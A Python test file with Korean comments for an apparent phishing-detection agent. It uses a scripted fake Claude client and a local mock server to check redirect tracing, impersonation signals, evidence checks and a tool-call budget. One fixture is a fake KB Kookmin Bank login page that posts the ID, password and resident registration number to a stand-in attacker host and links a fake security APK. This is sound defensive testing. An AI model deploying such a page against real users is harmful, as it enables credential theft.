"""판정 에이전트 오프라인 검사 — Claude 없이 도구·가드레일 확인

    python test_agent.py

가짜 Claude(ScriptedClient)가 정해진 순서로 도구 호출. 검사 항목 셋:
 ① 도구 반환값 정확성 (사칭 페이지 → 브랜드 불일치·비밀번호 폼·JS 리다이렉트 추적)
 ② 근거 검증 — 도구 결과에 있는 근거만 고위험 인정
 ③ 예산 — 도구 4번 초과 시 final_verdict 강제
"""

import http.server
import json
import os
import tempfile
import threading
import time
from types import SimpleNamespace

import judge_agent as agent

# ── 가짜 페이지 서버 ──────────────────────────────────────────────────────────

PAGES = {
    # 1홉: JS 리다이렉트 껍데기 (예전 코드가 "본문 없음"으로 끝나던 경우)
    "/go": "<html><head><script>location.replace('/hop2')</script></head><body></body></html>",
    # 2홉: meta refresh
    "/hop2": "<html><head><meta http-equiv='refresh' content='0;url=/secure'></head><body></body></html>",
    # 3홉: 사칭 로그인 — JS 렌더링 흉내로 본문 거의 없음, 폼·제목만 HTML에 잔존
    "/secure": """<html><head><title>KB국민은행 인터넷뱅킹 로그인</title>
        <script src="https://cdn.evil-tracker.xyz/a.js"></script></head>
        <body><div id="app"></div>
        <form action="https://collect.evil-data.ru/login" method="post">
          <input name="userId" placeholder="아이디"><input type="password" name="pw" placeholder="비밀번호">
          <input name="rrn" placeholder="주민등록번호"><button>로그인</button></form>
        <a href="/app/kbstar_security.apk">보안앱 설치</a></body></html>""",
    # 자바스크립트로 그리는 빈 껍데기 — <title>조차 없음 (실측: axa.co.kr·hi.co.kr·kyobo.com)
    "/jsonly": "<html><head><script src='/app.js'></script></head><body><div id='root'></div></body></html>",
    # 평범한 쇼핑몰
    "/shop": "<html><head><title>동네 반찬가게</title></head><body>" + "오늘의 반찬 특가 안내. 배송은 2~3일 걸립니다. 사업자등록번호 123-45-67890. " * 20 + "</body></html>",
}


class _H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        body = PAGES.get(self.path.split("?")[0])
        if body is None:
            self.send_response(404); self.end_headers(); return
        data = body.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *a):  # 조용히
        pass


def serve() -> str:
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return f"http://127.0.0.1:{srv.server_address[1]}"


# ── 가짜 Claude ───────────────────────────────────────────────────────────────


class ScriptedClient:
    """messages.create 호출마다 대본의 다음 도구 호출"""

    def __init__(self, script):
        self.script = list(script)
        self.calls = []
        self.messages = self

    def create(self, **kw):
        self.calls.append(kw)
        forced = kw["tool_choice"].get("name")
        if forced == "final_verdict" or not self.script:
            # 예산 소진으로 강제됐거나 대본 소진 → 지금까지 본 것으로 판정하는 시늉
            return self._use("final_verdict", {
                "risk": "MEDIUM", "type": "unverifiable",
                "reason": "예산 안에 다 확인하지 못했어요.", "advice": "돌아가는 것을 권해요.", "evidence": "",
            })
        name, args = self.script.pop(0)
        return self._use(name, args)

    @staticmethod
    def _use(name, args):
        blk = SimpleNamespace(type="tool_use", id=f"tu_{name}_{time.monotonic_ns()}", name=name, input=args)
        return SimpleNamespace(content=[blk], stop_reason="tool_use")


def deps(tmp):
    return agent.Deps(
        db_path=os.path.join(tmp, "t.db"),
        blocked_by=lambda url: "ut1-phishing" if "kb-star.top" in url else None,
        cache_lookup=lambda site: None,
    )


def agent_tools(run):
    """prefetch 단계를 뺀, Claude가 **추가로** 고른 도구들"""
    return [t["tool"] for t in run.trace if t.get("phase") == "agent"]


def main():
    base = serve()
    tmp = tempfile.mkdtemp()
    ok = 0
    # 네트워크 없이 실행 — RDAP 실제 호출은 맨 아래 ④에서만
    real_age = agent.domain_age_days
    agent.domain_age_days = lambda site, db: (None, "테스트: 조회 안 함")

    # ① 도구 — 리다이렉트 3홉 추적 + 페이지 신호
    r = agent.fetch_chain(f"{base}/go")
    assert r["final_url"].endswith("/secure"), r["chain"]
    assert len(r["chain"]) == 3, r["chain"]
    sig = agent.page_signals(r["html"], "https://kb-star.top/secure")
    assert sig["password_field"] and sig["asks_rrn"], sig
    assert sig["forms"][0]["external_action"] is True
    assert "국민은행" in sig["brand_mentions"], sig["brand_mentions"]
    assert sig["brand_domain_mismatch"] and "kbstar.com" in sig["brand_domain_mismatch"][0]["official"]
    assert sig["apk_links"], sig
    assert sig["js_only"] is True
    assert agent.official_domains_of("KB 국민은행") == ["kbstar.com", "kbcard.com", "kbfg.com"]
    assert agent.official_domains_of("듣보잡") == []
    assert agent.same_site("obank.kbstar.com", "kbstar.com") and not agent.same_site("kb-star.top", "kbstar.com")
    print("① 도구: 리다이렉트 3홉 → 사칭 신호(비밀번호·주민번호 폼·브랜드 불일치·APK) ✓"); ok += 1

    # ② 에이전트 루프 — 사칭 사례. 근거가 도구 결과에 있으므로 HIGH 유지
    script = [
        ("official_domain_of", {"brand": "KB국민은행"}),
        ("final_verdict", {
            "risk": "HIGH", "type": "impersonation",
            "reason": "국민은행을 사칭한 가짜 로그인 페이지예요.", "advice": "아이디와 비밀번호를 넣지 말고 돌아가세요.",
            "evidence": "KB국민은행 인터넷뱅킹 로그인 / official_domains kbstar.com / password",
        }),
    ]
    run = agent.run_agent(ScriptedClient(script), "fake", "CRITERIA", f"{base}/go", None, deps(tmp))
    assert run.verdict["risk"] == "HIGH", run.verdict
    pre = [t["tool"] for t in run.trace if t.get("phase") == "pre"]
    assert {"fetch_page", "page_signals", "check_blocklist", "lookup_cache", "domain_age"} <= set(pre), pre
    assert agent_tools(run) == ["official_domain_of"], run.trace
    assert run.final_url.endswith("/secure")
    assert run.llm_calls == 2, run.llm_calls
    print(f"② 사칭: 미리 모음 {pre} → 추가 도구 {agent_tools(run)} → HIGH ✓"); ok += 1

    # ② 근거 검증 — 도구 결과에 없는 근거로 HIGH → MEDIUM
    script = [
        ("final_verdict", {
            "risk": "HIGH", "type": "credentials",
            "reason": "카드번호를 요구해요.", "advice": "돌아가세요.",
            "evidence": "카드번호 16자리와 CVC를 입력하세요",   # 페이지에 없는 말
        }),
    ]
    run = agent.run_agent(ScriptedClient(script), "fake", "CRITERIA", f"{base}/shop", None, deps(tmp))
    assert run.verdict["risk"] == "MEDIUM", run.verdict
    print("② 근거 없는 HIGH → MEDIUM 강등 ✓"); ok += 1

    # ② 평범한 쇼핑몰 — fetch 1번에 LOW
    script = [
        ("final_verdict", {"risk": "LOW", "type": "none", "reason": "평범한 가게 페이지예요.", "advice": "그대로 보셔도 돼요.", "evidence": "오늘의 반찬 특가 안내"}),
    ]
    t0 = time.monotonic()
    run = agent.run_agent(ScriptedClient(script), "fake", "CRITERIA", f"{base}/shop", None, deps(tmp))
    assert run.verdict["risk"] == "LOW" and run.tool_calls == 0 and run.llm_calls == 1, (run.verdict, run.tool_calls, run.llm_calls)
    print(f"② 쇼핑몰: 미리 모음 → Claude 왕복 1번 → LOW ({time.monotonic() - t0:.2f}s) ✓"); ok += 1

    # ③ 예산 — 도구 무한 호출 대본. 4번에서 final_verdict 강제
    script = [("check_blocklist", {"host": f"h{i}.example"}) for i in range(10)]
    run = agent.run_agent(ScriptedClient(script), "fake", "CRITERIA", f"{base}/shop", None, deps(tmp))
    assert run.tool_calls == agent.MAX_TOOL_CALLS, run.tool_calls
    assert run.verdict["risk"] == "MEDIUM"
    print(f"③ 예산: 도구 {run.tool_calls}번에서 강제 종료 ✓"); ok += 1

    # ③ 차단 목록 도구
    run = agent.run_agent(ScriptedClient([("check_blocklist", {"host": "kb-star.top"}),
                                          ("final_verdict", {"risk": "HIGH", "type": "impersonation", "reason": "r", "advice": "a",
                                                             "evidence": "ut1-phishing"})]),
                          "fake", "CRITERIA", f"{base}/shop", None, deps(tmp))
    hit = [t for t in run.trace if t["tool"] == "check_blocklist" and t["args"].get("host") == "kb-star.top"]
    assert run.verdict["risk"] == "HIGH" and hit and hit[0]["summary"] == "ut1-phishing", run.trace
    print("③ 차단 목록 도구 + 목록 이름을 근거로 인정 ✓"); ok += 1

    # (네트워크) 도메인 등록일 — rdap.org 접속 시 example.com은 1995년
    agent.domain_age_days = real_age
    days, note = agent.domain_age_days("example.com", deps(tmp).db_path)
    if days is not None:
        assert days > 365 * 20, (days, note)
        days2, note2 = agent.domain_age_days("example.com", deps(tmp).db_path)
        assert "캐시" in note2, note2
        print(f"④ domain_age(example.com) = {days}일, 두 번째는 캐시 ✓"); ok += 1
    else:
        print(f"④ domain_age: 네트워크 없음/실패 → '{note}' (모름으로 처리됨) — 건너뜀")

    # ⑤ 자바스크립트로 그리는 페이지 — 도착 도메인이 공식 표에 있으면 왕복 한 번에 LOW
    # 가짜 서버는 127.0.0.1이라 표 대조가 불가 → 도메인 판별·표를 잠시 바꿔 끼움
    real_looks, real_brands = agent._looks_like_domain, agent.BRANDS
    agent._looks_like_domain = lambda q: real_looks(q) or q.startswith("127.0.0.1")
    agent.BRANDS = real_brands + [(("시험회사",), ("127.0.0.1",))]
    try:
        script = [("final_verdict", {"risk": "LOW", "type": "none", "reason": "시험회사 공식 사이트예요.",
                                     "advice": "그대로 보셔도 돼요.", "evidence": "127.0.0.1은(는) 시험회사의 공식 도메인이다"})]
        client = ScriptedClient(script)
        run = agent.run_agent(client, "fake", "CRITERIA", f"{base}/jsonly", None, deps(tmp))
        pre = [t for t in run.trace if t.get("phase") == "pre" and t["tool"] == "official_domain_of"]
        assert pre and pre[0]["summary"] == "시험회사 공식", run.trace
        first = client.calls[0]["messages"][0]["content"]
        assert "자바스크립트로 그리기 때문" in first and "공식 도메인 표에서 확인됐으니 저위험" in first, first
        assert run.verdict["risk"] == "LOW" and run.llm_calls == 1 and agent_tools(run) == [], run.trace
        print("⑤ JS 페이지 + 공식 도메인: 표를 미리 조회 → 왕복 1번 → LOW ✓"); ok += 1

        # 표에 없는 도메인으로 물으면 이름 대조로 흘러가지 않는다 (srchdiscounts.com → "nts" 별칭 사고)
        script = [("official_domain_of", {"brand": "srchdiscounts.com"}),
                  ("official_domain_of", {"brand": "www.axa.co.kr"}),
                  ("final_verdict", {"risk": "MEDIUM", "type": "unverifiable", "reason": "확인하지 못했어요.",
                                     "advice": "돌아가세요.", "evidence": ""})]
        run = agent.run_agent(ScriptedClient(script), "fake", "CRITERIA", f"{base}/shop", None, deps(tmp))
        q = {t["args"]["brand"]: json.loads(t["summary"]) if t["summary"].startswith("{") else t["summary"]
             for t in run.trace if t.get("phase") == "agent" and t["tool"] == "official_domain_of"}
        assert q["srchdiscounts.com"] == "표에 없음" and q["www.axa.co.kr"] == "AXA손해보험 공식", q
        print("⑤ 도메인으로 물으면 도메인 대조에서 끝남 (별칭 부분 일치로 안 흘러감) ✓"); ok += 1
    finally:
        agent._looks_like_domain, agent.BRANDS = real_looks, real_brands

    print(f"\n{ok}개 검사 통과")


if __name__ == "__main__":
    main()
